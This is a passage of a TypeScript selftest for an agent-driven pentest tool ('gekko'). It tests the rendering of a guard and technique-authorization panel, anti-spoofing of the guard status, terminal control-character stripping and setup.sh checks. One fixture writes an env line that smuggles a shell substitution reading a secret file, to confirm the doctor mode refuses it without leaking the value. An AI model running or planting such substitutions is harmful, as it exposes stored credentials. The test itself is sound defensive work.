  const rolesPi = resolveTheme(mk("dark", false, { accent: "\x1b[38;2;7;7;7m", dim: "\x1b[38;2;8;8;8m", border: "\x1b[38;2;9;9;9m" }));
  ok(rolesPi.accent === "\x1b[38;2;7;7;7m" && rolesPi.dim === "\x1b[38;2;8;8;8m" && rolesPi.border === "\x1b[38;2;9;9;9m", "008-AC9: los roles de Pi accent/dim/border se toman del tema (el acento es el de Pi)");

  // AC10: el guard no desaparece de la barra con ancho muy corto
  const stFa = buildPanelState(rtFa, {}, 1000);
  ok([5, 10, 12, 40].every((w) => [true, false].every((rv) => { const b = renderBar(stFa, w, rv); return vlen(b) <= w && b.includes(w >= 10 ? "guard" : "gua"); })), "008-AC10: con guard FALLÓ la barra conserva el guard a 5-40 cols, con o sin rail");
  ok([{ branch: "日".repeat(30), model: "m" }, { model: "한".repeat(30) }, { branch: "😀".repeat(30), model: "m" }].every((x) => [true, false].every((rv) => wv(renderBar(stBar(x), 80, rv)) <= 80)), "008-AC10: la barra cuenta celdas, no code points (CJK/emoji ≤ 80)");
  ok(((): boolean => { try { return [[undefined, 5, null, {}], null, undefined].every((x) => typeof renderBar(stBar({}), 100, false, x as any) === "string"); } catch { return false; } })(), "008-AC13: estados de extensión no-string o nulos no tumban la barra");

  // AC11: caducidad también colapsada, con ts futuro, NaN y reloj ausente
  const gOpen = (st: PanelState, u: PanelUi, now: number) => gRow(renderRail(st, 48, 60, TH, u, now).lines.map(plain));
  ok(/^▸ GUARD {2,}guard \?$/.test(gOpen(stR, { open: { guard: false } }, 1000 + 10_001)) && /^▸ GUARD {2,}guard ON · DEFAULT$/.test(gOpen(stR, { open: { guard: false } }, 1000)), "008-AC11: colapsada y caduca → `guard ?` (no `guard ON`); fresca conserva el resumen");
  ok([{ ...stR, ts: 1e308 }, { ...stR, ts: 99999999999999999 }].every((s) => /^▾ GUARD {2,}guard \?$/.test(gOpen(s, U0, 1.7e12))) && /^▾ GUARD {2,}guard \?$/.test(gOpen(stR, U0, 1000 - 5000)), "008-AC11: un ts en el futuro cuenta como caducado");
  ok(/^▾ GUARD {2,}guard \?$/.test(gOpen(stR, U0, NaN)) && /^▾ GUARD {2,}guard \?$/.test(gOpen(stR, U0, undefined as any)), "008-AC11: un reloj NaN/ausente cuenta como caducado");
  // GAP-61: la ventana es un parámetro (el sidebar pasa el reloj real y GEKKO_STALE_MS, sin reescalar el ts)
  const gWin = (ts: number, now: number, win: number) => gRow(renderRail({ ...stR, ts }, 48, 60, TH, U0, now, win).lines.map(plain));
  ok(/^▾ GUARD {2,}guard \?$/.test(gWin(1000, 4000, 1500)) && /^▾ GUARD {2,}ON$/.test(gWin(1000, 2500, 1500)), "008-AC11: una ventana más corta que 10 s acorta la caducidad (3 s con 1500 ms → `guard ?`)");
  ok(/^▾ GUARD {2,}ON$/.test(gWin(1000, 61_000, 600_000)) && /^▾ GUARD {2,}guard \?$/.test(gWin(1000 + 3_600_000, 1000, 600_000)) && /^▾ GUARD {2,}guard \?$/.test(gWin(1000, 1000, NaN)),
    "008-AC11: una ventana larga no vuelve vigente un ts futuro; una ventana NaN caduca");
  {
    const sb = readFileSync(join(import.meta.dirname, "gekko-sidebar.mjs"), "utf-8");
    ok(/renderRail\(good, cols, [^\n]*, ui, Date\.now\(\), STALE\)/.test(sb) && !/\beff\b/.test(sb), "008-AC11: el sidebar pasa el reloj real y la ventana a renderRail (texto del archivo; no reescala el ts)");
  }
  // GAP-68: lo que no es la card GUARD no puede dibujar algo que se lea como su encabezado o su fila
  {
    const rtI = newRuntime(0); rtI.guard = { present: true, ok: false }; rtI.scope = ["guard  ON", "10.0.0.1"];
    rtI.shells.shells.push({ name: "guard  ON", state: "open", lastValidCheck: 0 } as any);
    const stI = buildPanelState(rtI, {}, 1000), lnI = renderRail(stI, 48, 60, TH, U0, 1000).lines.map(plain);
    ok(lnI.includes('  · "guard  ON"') && lnI.some((l) => /^  ● "guard  ON" {2,}open$/.test(l)) && lnI.includes("  · 10.0.0.1") && lnI.filter((l) => /^  \S guard\b/.test(l)).every((l) => /^  ✗ guard {2,}FALLÓ$/.test(l)) && lnI.filter((l) => /^  \S guard\b/.test(l)).length === 1,
      "008-AC20: un host o una shell que se llama `guard  ON` se dibuja entre comillas; la única fila `guard` es la genuina");
    const stF = clone(stI); stF.cards.push({ id: "x", title: "GUARD", right: "ON", summary: "guard ON", pinned: false, rows: [{ glyph: "●", role: "ok", label: "\u00a0Guard", value: "ON" }, { glyph: "·", role: "dim", label: "guardian", value: "" }] });
    const lnF = renderRail(stF, 48, 60, TH, U0, 1000).lines.map(plain);
    ok(lnF.some((l) => /^▾ "GUARD" {2,}ON$/.test(l)) && lnF.some((l) => /^  ● "\u00a0Guard" {2,}ON$/.test(l)) && lnF.includes("  · guardian") && lnF.filter((l) => /^[▾▸] GUARD\b/.test(l)).length === 1,
      "008-AC20: una card ajena titulada GUARD y su fila `guard` (con NBSP delante, otra caja) salen entre comillas; `guardian` no");
  }
  // GAP-68: parsePanelState exige la card GUARD primera, única, fijada y coherente con bar.guard
  ok(rej((s) => { s.cards = []; }) && rej((s) => { s.cards.shift(); }) && rej((s) => { s.cards.push(clone(s.cards[0])); }) && rej((s) => { s.cards.reverse(); }) && rej((s) => { s.cards[0].pinned = false; }),
    "008-AC1: rechaza un estado sin card GUARD, con dos, con GUARD fuera del primer lugar o sin fijar");
  ok(rej((s) => { s.bar.guard = "FALLÓ"; }) && rej((s) => { s.cards[0].right = "FALLÓ"; }) && rej((s) => { s.cards[0].rows[0].value = "FALLÓ"; }) && rej((s) => { s.cards[0].rows.shift(); })
    && rej((s) => { s.cards[0].rows.push(clone(s.cards[0].rows[0])); }) && rej((s) => { for (const o of [s.bar, s.cards[0], s.cards[0].rows[0]]) for (const k of ["guard", "right", "value"]) if (o[k] === "ON") o[k] = "OK"; }),
    "008-AC1: rechaza un estado cuyo guard no coincide entre la barra, el encabezado y la fila, con la fila ausente o repetida, o con una palabra que no es ON/FALLÓ/AUSENTE");
  ok(["guard\u200b", "\u200bguard", "guard\t", " guard", "Guard", "GUARD", "gu​ard", "gu\x1b[0mard", "g\x7fuard"].every((l) => rej((s) => { s.cards[0].rows.push({ glyph: "●", role: "ok", label: l, value: "ON" }); }))
    && ["guard​", " guard", "Guard"].every((l) => rej((s) => { s.cards[0].rows[0].label = l; })),
    "008-AC1: rechaza una segunda fila en la card GUARD cuya etiqueta se dibuja como `guard` (carácter invisible delante, detrás o dentro, tabulador, espacio u otra caja) y una fila única cuya etiqueta no es exactamente `guard`");

  // AC12: tope por defecto en toda card, pliegue de TÉCNICAS, costo lineal en nº de cards, ids heredados
  const many = (n: number) => Array.from({ length: n }, (_, i) => ({ glyph: "·", role: "dim", label: `r${i}`, value: "" }));
  for (const [id, cap] of [["guard", 12], ["tecnicas", 10], ["hallazgos", 8], ["kb", 6], ["sesion", 8]] as const) {
    const sx: PanelState = clone(stR); sx.cards.find((c) => c.id === id)!.rows = many(1000);
    const bx = blk(renderRail(sx, 48, 400, TH, U0, 1000).lines.map(plain), id === "guard" ? "GUARD" : sx.cards.find((c) => c.id === id)!.title);
    ok(bx.length === cap + 1 && bx[cap].includes(`+${1000 - cap} más`), `008-AC12: la card ${id} con 1000 filas dibuja su tope (${cap}) y \`… +${1000 - cap} más\``);
  }
  const rtAll = newRuntime(0); rtAll.mode.effective = "aggressive"; rtAll.auth = POLICY_TECHNIQUES.map((t) => ({ target: "*", action: t.key, until: 5000 }));
  const bAll = blk(renderRail(buildPanelState(rtAll, {}, 1000), 48, 60, TH, U0, 1000).lines.map(plain), "TÉCNICAS");
  ok(bAll.length === 9 && bAll.slice(0, 8).every((l) => l.startsWith("  ✓ ")) && bAll[8] === "  ? log-cleanup (obligatorio)" && !bAll.some((l) => l.includes("más")),
    "008-AC12: TÉCNICAS con las ocho tildadas en AGRESIVO dibuja las ocho y la fila `? log-cleanup (obligatorio)`, sin `… +1 más`");
  const bCamb = blk(renderRail(stR, 48, 400, TH, { open: { cambios: true } }, 1000).lines.map(plain), "CAMBIOS");
  ok(bCamb.length === 3 && /^  · archivos {2,}3$/.test(bCamb[0]) && /^  \+ añadidas {2,}4$/.test(bCamb[1]) && /^  - borradas {2,}5$/.test(bCamb[2]),
    "008-AC12: CAMBIOS desplegada dibuja sus tres filas (archivos, añadidas, borradas), sin `… +1 más`");
  const bNew = blk(renderRail(buildPanelState(newRuntime(0), {}, 1000), 48, 60, TH, U0, 1000).lines.map(plain), "TÉCNICAS");
  ok(bNew.join("|") === ["  ✗ bruteforce", ...POLICY_TECHNIQUES.slice(1).map((t) => `  ? ${t.key}`), "  ? log-cleanup (obligatorio)"].join("|"),
    "008-AC12: TÉCNICAS de un runtime nuevo dibuja una fila por técnica con su nombre (las que preguntan no se pliegan), sin `… +N más`");
  const stMany: PanelState = clone(stR); stMany.cards = Array.from({ length: 20000 }, (_, i) => ({ ...clone(stR.cards[1]), id: "c" + i }));
  const t0 = Date.now(); renderRail(stMany, 48, 40, TH, U0, 1000);
  ok(Date.now() - t0 < 500, `008-AC12: 20000 cards se dibujan en tiempo lineal (${Date.now() - t0} ms)`);
  const stId: PanelState = clone(stR); ["constructor", "toString", "__proto__"].forEach((id, i) => { stId.cards[1 + i].id = id; });
  ok(renderRail(stId, 48, 60, TH, U0, 1000).lines.map(plain).filter((l) => l.startsWith("  · 10.0.0.1")).length === 1 && renderRail(stId, 48, 60, TH, U0, 1000).lines.map(plain).some((l) => l.includes("rev")), "008-AC12: un id de card heredado de Object.prototype no rompe tope ni plegado");

  // AC14: los reductores no mutan (fixtures congeladas; snapshot del singleton `runtime` tomado al inicio del selftest)
  const df = (o: any): any => { Object.freeze(o); for (const v of Object.values(o)) if (v && typeof v === "object" && !Object.isFrozen(v)) df(v); return o; };
  const stZ: PanelState = df(clone(stR)), stZb: PanelState = df({ ...clone(stR), bar: { ...clone(stR.bar), guard: "FALLÓ" } }), uZ: PanelUi = df({ open: {} });
  let threw = false;
  try {
    for (const s of [stZ, stZb]) {
      const hz = renderRail(s, 48, 60, TH, uZ, 1000).hits;
      for (const k of ["j", "k", "up", "down", "enter", "space", "a", "z", "1", "2", "3", "4", "5", "6", "7", "8", "9", "x", "m", "g"]) handleKey(s, uZ, k);
      for (let y = 0; y < 80; y++) toggleAt(s, uZ, hz, y);
    }
  } catch { threw = true; }
  ok(!threw && JSON.stringify(runtime) === runtimeAtStart, "008-AC14: ninguna tecla ni click (ni los casos previos de AC7) muta el estado, la UI ni el runtime compartido");

  // AC20: glifos de control de un carácter, y bidi/separadores/tags que no estaban en la lista
  const stCtl: PanelState = clone(stR); stCtl.cards[1].rows = ["\x1b", "\r", "\x9b", "\x07"].map((g) => ({ glyph: g, role: "ok", label: "x", value: "" }));
  const oCtl = renderRail(stCtl, 48, 60, TH, U0, 1000).lines.join("\n").replace(new RegExp(ROLE_RE.source.slice(1, -1), "g"), "").replace(/\x1b\[48;2;\d{1,3};\d{1,3};\d{1,3}m/g, "").replace(/\x1b\[(?:0|1|2|4|22|24)m/g, "");
  ok(!/[\x00-\x09\x0b-\x1f\x7f-\x9f]/.test(oCtl), "008-AC20: un glifo de control de un carácter (ESC, CR, CSI 0x9b, BEL) no llega a la terminal");
  const EXO = "a\u2066b\u2069c\u061cd\u2060e\ufeffF\u2028g\u2029h\u{e0041}i\ufff9j\ufffak\ufffbl";
  const BADCH = /[\u061c\u2028\u2029\u2060-\u2069\ufeff\ufff9-\ufffb]|[\u{e0000}-\u{e007f}]/u;
  ok(stripControl(EXO) === "abcdeFghijkl", "008-AC20: stripControl quita isolates bidi, ALM, word joiner, BOM, LS/PS, tags e interlinear");
  const stExo: PanelState = clone(stR); stExo.cards[0].title = "G" + EXO; stExo.cards[1].rows[0].label = EXO; stExo.bar.branch = EXO;
  ok(!BADCH.test(renderRail(stExo, 48, 60, TH, U0, 1000).lines.join("")) && !BADCH.test(renderBar(stExo, 100, false, [EXO])), "008-AC20: rail y barra no emiten esos caracteres aunque el JSON los traiga");

  // AC17: el contador por AC cuenta por prefijo y detecta un AC esperado en cero.
  ok(missingAcs(new Map([[1, 3]]), [1, 2]).join() === "2" && missingAcs(new Map([[1, 1]]), [1]).length === 0, "008-AC17: missingAcs detecta un AC esperado con cero casos");

  // AC16: setup.sh con PATH sintético y binarios falsos; CHECK_ONLY sale antes de instalar/escribir.
  {
    const tmp = mkdtempSync(join(tmpdir(), "gekko-ac16-"));
    const setup = join(import.meta.dirname, "..", "setup.sh");
    const fake = (n: string, out: string) => { const f = join(tmp, n); writeFileSync(f, `#!/bin/sh\necho "${out}"\n`); chmodSync(f, 0o755); };
    for (const n of ["npm", "git", "python3"]) fake(n, "x");
    const dn = spawnSync("sh", ["-c", "command -v dirname"]).stdout.toString().trim(); symlinkSync(dn, join(tmp, "dirname"));
    const run = (tmuxOut: string | null, nodeOut: string | null) => {
      for (const [n, o] of [["tmux", tmuxOut], ["node", nodeOut]] as const) { try { rmSync(join(tmp, n)); } catch {} if (o !== null) fake(n, o); }
      const r = spawnSync("/bin/bash", [setup], { env: { PATH: tmp, GEKKO_SETUP_CHECK_ONLY: "1", HOME: tmp }, encoding: "utf8" });
      return { code: r.status, err: r.stderr + r.stdout };
    };
    const good = run("tmux 3.2a", "v22.19.0");
    ok(good.code === 0, "008-AC16: tmux 3.2a + node 22.19 pasan el chequeo y salen 0 en modo check-only");
    ok(run("tmux next-3.5", "v22.19.0").code === 0, "008-AC16: tmux next-3.5 cuenta como 3.5 y pasa");
    ok(run("tmux 3.1c", "v22.19.0").code === 1 && /tmux/.test(run("tmux 3.1c", "v22.19.0").err), "008-AC16: tmux 3.1c falla y dice qué instalar");
    ok(run("tmux 3.2a", "v22.18.0").code === 1 && /node/.test(run("tmux 3.2a", "v22.18.0").err), "008-AC16: node 22.18 falla y dice qué instalar");
    ok(run("tmux 3.2a", "v22.19.0").code === 0 && run("tmux 3.2a", "v21.9.0").code === 1, "008-AC16: node 21.9 falla aunque su menor sea mayor (compara mayor primero)");
    ok(run(null, "v22.19.0").code === 1 && run("tmux 3.2a", null).code === 1, "008-AC16: tmux o node ausentes terminan con error");
    // node de Debian/Kali: versión válida pero compilado sin TypeScript (process.features.typescript === false)
    fake("tmux", "tmux 3.2a"); writeFileSync(join(tmp, "node"), `#!/bin/sh\n[ "$1" = --version ] && echo v24.21.0 || echo false\n`); chmodSync(join(tmp, "node"), 0o755);
    const noTs = spawnSync("/bin/bash", [setup], { env: { PATH: tmp, GEKKO_SETUP_CHECK_ONLY: "1", HOME: tmp }, encoding: "utf8" });
    ok(noTs.status === 1 && /TypeScript/.test(noTs.stderr + noTs.stdout), "008-AC16: node sin soporte TypeScript falla y dice qué instalar");
    rmSync(tmp, { recursive: true, force: true });
  }

  // setup.sh completo sobre una copia en un repo temporal: la key de provider guardada (variable de
  // shell, sin exportar) tiene que llegar al bloque que escribe la config de Pi. PATH propio sin
  // curl real ni herdr: no toca la red, no instala nada y no escribe fuera del directorio temporal.
  {
    const prev = cur; req("REQ-CFG-001");
    const root = join(import.meta.dirname, "..");
    const tmp = mkdtempSync(join(tmpdir(), "gekko-cfg-"));
    const bin = join(tmp, "bin"); mkdirSync(bin);
    for (const [n, out] of [["node", "v22.19.0"], ["npm", "x"], ["git", "x"], ["tmux", "tmux 3.4"], ["pi", "1.12.0"]]) { writeFileSync(join(bin, n), `#!/bin/sh\necho "${out}"\n`); chmodSync(join(bin, n), 0o755); }
    for (const n of ["python3", "dirname", "grep", "head", "sed", "mkdir", "cat", "chmod"]) symlinkSync(spawnSync("sh", ["-c", `command -v ${n}`]).stdout.toString().trim(), join(bin, n));
    const run = (name: string, providerLine: string, input: string | Buffer, seed = "", modelsSeed = "", url: string | Buffer = "http://127.0.0.1:9/v1", model = "m-test") => {
      const repo = join(tmp, name, "repo"), home = join(tmp, name, "home");
      mkdirSync(join(repo, "toolbox"), { recursive: true }); mkdirSync(join(repo, ".gekko-state")); mkdirSync(home);
      mkdirSync(join(repo, "tools"));
      mkdirSync(join(repo, ".claude", "tools", "findings_pkg"), { recursive: true });
      if (seed) { mkdirSync(join(home, ".pi", "agent"), { recursive: true }); writeFileSync(join(home, ".pi", "agent", "subagents.json"), seed); }
      if (modelsSeed) { mkdirSync(join(home, ".pi", "agent"), { recursive: true }); writeFileSync(join(home, ".pi", "agent", "models.json"), modelsSeed); }
      for (const f of ["setup.sh", "toolbox/models.json", "toolbox/scope.txt.example", "tools/setup_profile.py", "tools/setup_compat.py", "tools/setup-capabilities.json",
        "tools/setup_onboarding.py", "tools/setup-pi-lock.json",
        ...["contract", "cut", "history", "io_safe", "postgres"].map((m) => `.claude/tools/findings_pkg/${m}.py`)]) {
        copyFileSync(join(root, f), join(repo, f));
      }
      const envPrefix = Buffer.from('export GEKKO_LLM_URL="'), envSuffix = Buffer.from(`"\nexport GEKKO_LLM_KEY="k"\n${model ? `export GEKKO_MODEL="${model}"\n` : ""}${providerLine}`);
      const envPath = join(repo, ".gekko-state", "env"), envBefore = Buffer.concat([envPrefix, Buffer.isBuffer(url) ? url : Buffer.from(url), envSuffix]);
      writeFileSync(envPath, envBefore);
      const r = spawnSync("/bin/bash", [join(repo, "setup.sh")], { env: { PATH: bin, HOME: home }, input, encoding: "utf8" });
      let target = "", providers: string[] = [], sub: any = {}, cw = 0, mt = 0, aliasCw = 0, aliasMt = 0, aliasEnforce: any = undefined, reserve = 0, provEnv = "", providerIds: string[] = [], urlEnv = "", provKey = "";
      try {
        const al = JSON.parse(readFileSync(join(home, ".pi", "agent", "modealias.json"), "utf8")).aliases[0];
        target = al.target; aliasCw = al.contextWindow; aliasMt = al.maxTokens; aliasEnforce = al.enforceContextWindow;
        const mj = JSON.parse(readFileSync(join(home, ".pi", "agent", "models.json"), "utf8")).providers;
        providers = Object.keys(mj);
        providerIds = mj.provider.models.map((m: any) => m.id);
        const fm = mj.provider.models.find((m: any) => m.id === "m-test"); cw = fm.contextWindow; mt = fm.maxTokens;
        sub = JSON.parse(readFileSync(join(home, ".pi", "agent", "subagents.json"), "utf8"));
        reserve = JSON.parse(readFileSync(join(home, ".pi", "agent", "settings.json"), "utf8")).compaction.reserveTokens;
      } catch {}
      try { provEnv = /^export GEKKO_PROVIDER="(.*)"$/m.exec(readFileSync(join(repo, ".gekko-state", "env"), "utf8"))?.[1] ?? ""; } catch {}
      try { provKey = /^export GEKKO_PROVIDER_KEY="(.*)"$/m.exec(readFileSync(join(repo, ".gekko-state", "env"), "utf8"))?.[1] ?? ""; } catch {}
      try { urlEnv = /^export GEKKO_LLM_URL="(.*)"$/m.exec(readFileSync(join(repo, ".gekko-state", "env"), "utf8"))?.[1] ?? ""; } catch {}
      return { code: r.status, err: r.stderr + r.stdout, target, providers, sub, cw, mt, aliasCw, aliasMt, aliasEnforce, reserve, provEnv, providerIds, urlEnv, provKey,
        envUnchanged: readFileSync(envPath).equals(envBefore) };
    };
    const pinned = (s: any) => s.maxConcurrent === 1 && s.maxConcurrentForeground === 1 && s.maxSubagentDepth === 0 && s.backgroundByDefault === false;
    const saved = run("a", `export GEKKO_PROVIDER_KEY="s"\n`, "n\n", `{"backgroundByDefault": true, "otro": 1}`);
    ok(saved.code === 0 && saved.target === "provider/m-test" && saved.providers.includes("provider") && saved.provKey === "s", "setup.sh: con el modelo y la key guardados, el alias apunta a provider/<modelo> y existe el provider público");
    ok(saved.cw === 262144 && saved.mt === 32768 && saved.aliasCw === 262144 && saved.aliasMt === 32768 && saved.aliasEnforce === false && saved.reserve === 32768 && saved.provEnv === "provider",
      "setup.sh: provider + m-test por defecto (aunque el env guardado traiga otro modelo), con contexto 256k, maxTokens 32k, y GEKKO_PROVIDER=provider para el launcher");
    const none = run("b", "", "\n", "", "", "http://127.0.0.1:9/v1", "");
    ok(none.code === 1 && none.providers.length === 0 && none.target === "", "setup.sh: sin GEKKO_MODEL aborta y no escribe la config de Pi");
    const fresh = run("c", "", "n\n");
    ok(fresh.code === 0 && fresh.provKey === "k", "setup.sh: sin clave propia del provider reutiliza GEKKO_LLM_KEY");
    req("REQ-CFG-002");
    ok(pinned(fresh.sub), "setup.sh: sin subagents.json previo lo deja de a uno, sin anidar y sólo en foreground");
    ok(pinned(saved.sub) && saved.sub.otro === 1, "setup.sh: pisa un backgroundByDefault true previo y conserva las claves ajenas");
    req("REQ-CFG-001");
    const userModels = JSON.stringify({ providers: { provider: { baseUrl: "http://x/v1", apiKey: "${GEKKO_PROVIDER_KEY}", api: "openai-completions", compat: {}, models: [{ id: "modelo-mio", contextWindow: 262144, maxTokens: 32768, reasoning: true, input: ["text"] }] } } });
    const seeded = run("d", `export GEKKO_PROVIDER_KEY="s"\n`, "n\n", "", userModels);
    ok(seeded.code === 0 && seeded.providerIds.includes("modelo-mio") && seeded.providerIds.includes("m-test"), "setup.sh: conserva un modelo propio del usuario (modelo-mio) en provider y agrega los nuestros");
    // una URL pegada con CRLF o con espacios alrededor se limpia antes de validar y de guardar; el esquema y el /v1 se siguen exigiendo
    req("REQ-CFG-003");
    const key = `export GEKKO_PROVIDER_KEY="s"\n`;
    const padded = run("e", key, "n\n", "", "", " \thttps://127.0.0.1:9/v1 \r");
    ok(padded.code === 0 && padded.urlEnv === "https://127.0.0.1:9/v1", `setup.sh: una URL con espacio, tab y CR alrededor se acepta y se guarda limpia (${JSON.stringify(padded.urlEnv)})`);
    const scheme = run("f", key, "n\n", "", "", "ftp://127.0.0.1:9/v1 ");
    ok(scheme.code === 1 && scheme.providers.length === 0 && /must be http\(s\)/.test(scheme.err)
      && !scheme.err.includes("ftp://"), "setup.sh: limpiar no acepta otro esquema y el error no reproduce la URL");
    const suffix = run("g", key, "n\n", "", "", "http://127.0.0.1:9/api\r");
    ok(suffix.code === 1 && suffix.providers.length === 0, "setup.sh: limpiar no acepta una URL sin /v1 al final");
    writeFileSync(join(bin, "curl"), "#!/bin/sh\nprintf 000\nexit 7\n", { mode: 0o700 });
    const broken = run("h", key, "n\n", "", "", Buffer.from("http://invalid.test\xc3:8080/v1", "latin1"));
    ok(broken.code === 1 && !broken.providers.length && broken.envUnchanged && broken.err.includes("GEKKO_LLM_URL")
      && !/invalid\.test|Traceback|probando Provider/.test(broken.err), "setup.sh: rechaza UTF-8 incompleto sin modificar el perfil ni revelar la URL");
    const offline = run("i", key, "n\n");
    ok(offline.code === 1 && !offline.providers.length && /could not connect/.test(offline.err)
      && !offline.err.includes("000000"), "setup.sh: si curl escribe 000 y falla, rechazar el guardado deja el perfil intacto");
    req("REQ-CFG-004");
    rmSync(join(bin, "curl"));
    const pi = join(bin, "pi");
    ok(saved.err.includes(pi) && saved.err.includes("1.12.0"), "095: muestra el ejecutable y la versión antes de escribir el perfil");
    for (const [name, command] of [
      ["pre", "echo 1.12.0-rc.1"], ["failed", "echo 1.12.0\nexit 1"],
      ["extra", "printf '1.12.0\\n\\n'"], ["nul", "printf '1.12.0\\000\\n'"],
    ]) {
      writeFileSync(pi, `#!/bin/sh\n${command}\n`);
      const result = run(name, key, "n\n");
      ok(result.code === 1 && result.err.includes("type -a pi") && !result.providers.length,
        `095: no activa el perfil cuando el Pi elegido por PATH es inválido (${name})`);
    }
    for (const script of ["setup_profile_selftest.py", "setup_compat_selftest.py"]) {
      const verified = spawnSync("python3", ["-B", join(root, "tools", script)], { encoding: "utf8" });
      ok(verified.status === 0, `setup local: ${script} (${verified.stderr})`);
    }
    req("REQ-CFG-007");
    const doctorRepo = join(tmp, "doctor", "repo"), doctorHome = join(tmp, "doctor", "home"), doctorBin = join(tmp, "doctor", "bin");
    const doctorCfg = join(doctorHome, ".pi", "agent"), doctorState = join(doctorRepo, ".gekko-state");
    mkdirSync(join(doctorRepo, "tools"), { recursive: true }); mkdirSync(join(doctorRepo, "toolbox"), { recursive: true });
    mkdirSync(doctorCfg, { recursive: true }); mkdirSync(doctorState, { recursive: true, mode: 0o700 }); mkdirSync(doctorBin, { recursive: true });
    copyFileSync(join(root, "setup.sh"), join(doctorRepo, "setup.sh"));
    copyFileSync(join(root, "tools", "setup_profile.py"), join(doctorRepo, "tools", "setup_profile.py"));
    copyFileSync(join(root, "toolbox", "gekko-guard.ts"), join(doctorRepo, "toolbox", "gekko-guard.ts"));
    cpSync(join(root, "toolbox", "guard"), join(doctorRepo, "toolbox", "guard"), { recursive: true });
    writeFileSync(join(doctorCfg, "models.json"), '{"providers":{"primary":{"baseUrl":"http://127.0.0.1:9/v1","models":[]}}}\n');
    writeFileSync(join(doctorCfg, "modealias.json"), '{"aliases":[{"id":"sub-128k"}]}\n');
    writeFileSync(join(doctorCfg, "subagents.json"), '{"maxConcurrent":1,"maxConcurrentForeground":1,"maxSubagentDepth":0,"backgroundByDefault":false}\n');
    const doctorEnv = join(doctorState, "pi-hitl.env");
    writeFileSync(doctorEnv, 'export GEKKO_LLM_URL="http://127.0.0.1:9/v1"\nexport GEKKO_LLM_KEY="doctor-secret"\n');
    chmodSync(doctorState, 0o700); chmodSync(doctorEnv, 0o600);
    const real = (name: string) => spawnSync("sh", ["-c", `command -v ${name}`], { encoding: "utf8" }).stdout.trim();
    for (const name of ["python3", "dirname", "env"]) symlinkSync(real(name), join(doctorBin, name));
    const doctorTool = (name: string, body: string) => { writeFileSync(join(doctorBin, name), `#!/bin/sh\n${body}\n`); chmodSync(join(doctorBin, name), 0o755); };
    doctorTool("git", '[ "$3" = config ] && echo .githooks'); doctorTool("npm", "echo npm"); doctorTool("pi", "echo 1.12.0"); doctorTool("tmux", "echo 'tmux 3.4'");
    doctorTool("docker", 'case "$1 $2" in "info "*) exit 0;; "image inspect") [ "$3" = "gekko-toolbox:latest" ] && exit 0;; esac; exit 1');
    doctorTool("go", 'echo "go version go1.26.0 linux/amd64"');
    const doctorNode = (version: string, ts: string) => doctorTool("node", `[ "$1" = --version ] && { echo ${version}; exit; }; [ "$1" = -p ] && { echo ${ts}; exit; }`);
    doctorNode("v22.19.0", "strip");
    const doctorTree = (base: string) => {
      const rows: string[] = [];
      const walk = (rel: string) => {
        const path = join(base, rel), info = lstatSync(path); rows.push(`${rel}:${info.mode & 0o777}:${info.isDirectory() ? "d" : info.isSymbolicLink() ? `l:${readlinkSync(path)}` : `f:${readFileSync(path).toString("hex")}`}`);
        if (info.isDirectory()) for (const name of readdirSync(path).sort()) walk(join(rel, name));
      };
      walk(""); return rows.join("\n");
    };
    const doctorRun = (extra: Record<string, string> = {}) => spawnSync("/bin/bash", [join(doctorRepo, "setup.sh"), "--doctor"], {
      env: { PATH: doctorBin, HOME: doctorHome, PI_CODING_AGENT_DIR: doctorCfg, GEKKO_WS_ROOT: doctorRepo, ...extra }, encoding: "utf8",
    });
    const beforeDoctor = doctorTree(doctorRepo), healthyDoctor = doctorRun(), afterDoctor = doctorTree(doctorRepo);
    ok(healthyDoctor.status === 0 && /\[OK\]/.test(healthyDoctor.stdout) && healthyDoctor.stdout.includes("[OK] go >= 1.26 disponible") && !healthyDoctor.stdout.includes("doctor-secret") && beforeDoctor === afterDoctor,
      "setup --doctor sano sale 0, informa OK (incluido go >= 1.26), no filtra secretos y deja el árbol byte-idéntico");
    const noDockerBin = join(doctorState, "bin-nodocker");
    mkdirSync(noDockerBin, { recursive: true });
    for (const name of readdirSync(doctorBin)) if (name !== "docker") symlinkSync(join(doctorBin, name), join(noDockerBin, name));
    const noDockerRes = doctorRun({ PATH: noDockerBin });
    ok(noDockerRes.status === 1 && /\[FAIL\].*docker ausente/.test(noDockerRes.stdout),
      "097 AC5: setup --doctor falla cerrado cuando docker está ausente de PATH");
    writeFileSync(doctorEnv, 'export GEKKO_LLM_KEY=$(cat /tmp/doctor-secret-value)\n');
    const injectedDoctor = doctorRun();
    ok(injectedDoctor.status === 1 && /\[FAIL\]/.test(injectedDoctor.stdout) && /no se ejecuta shell/.test(injectedDoctor.stdout) && !injectedDoctor.stdout.includes("doctor-secret-value"),
      "setup --doctor rehúsa sustitución de shell con remediación y sin filtrar el valor");
    const safeEnv = join(doctorState, "safe.env"), linkedEnv = join(doctorState, "linked.env");
    writeFileSync(safeEnv, 'export GEKKO_LLM_URL="http://127.0.0.1:9/v1"\nexport GEKKO_LLM_KEY="doctor-secret"\n'); symlinkSync(safeEnv, linkedEnv);
    const linkedDoctor = doctorRun({ GEKKO_HITL_ENV: linkedEnv });
    ok(linkedDoctor.status === 1 && /\[FAIL\].*inseguro/.test(linkedDoctor.stdout) && !linkedDoctor.stdout.includes("doctor-secret"),
      "setup --doctor rehúsa pi-hitl.env enlazado sin filtrar secretos");
    doctorNode("v22.18.0", "strip");
    ok(doctorRun({ GEKKO_HITL_ENV: safeEnv }).status === 1, "setup --doctor bloquea Node anterior a 22.19");
    doctorNode("v22.19.0", "false");
    ok(doctorRun({ GEKKO_HITL_ENV: safeEnv }).status === 1, "setup --doctor bloquea Node sin TypeScript strip/transform");
    doctorNode("v22.19.0", "strip");
    writeFileSync(join(doctorCfg, "models.json"), '{"providers":{"primary":{"baseUrl":"$GEKKO_LLM_URL","models":[]}}}\n');
    ok(doctorRun({ GEKKO_HITL_ENV: safeEnv }).status === 1, "setup --doctor bloquea baseUrl con $ en models.json");
    req("REQ-CFG-005");
    const easy = (cases: string) => spawnSync("python3", ["-B", join(root, "tools", "setup_onboarding_selftest.py"), cases], { encoding: "utf8" });
    const extensions = easy("ExtensionTests");
    ok(extensions.status === 0, `preparación opcional y verificación de extensiones (${extensions.stderr})`);
    req("REQ-CFG-006");
    const database = easy("DatabaseTests");
    ok(database.status === 0, `preparación local de PostgreSQL (${database.stderr})`);
    rmSync(tmp, { recursive: true, force: true }); cur = prev;
  }

  // ── T9 publish tick (AC21 + the inputs it feeds) ──
  {
    const calls: string[] = [];
    const mkIo = (led: string | null): PanelIo => ({
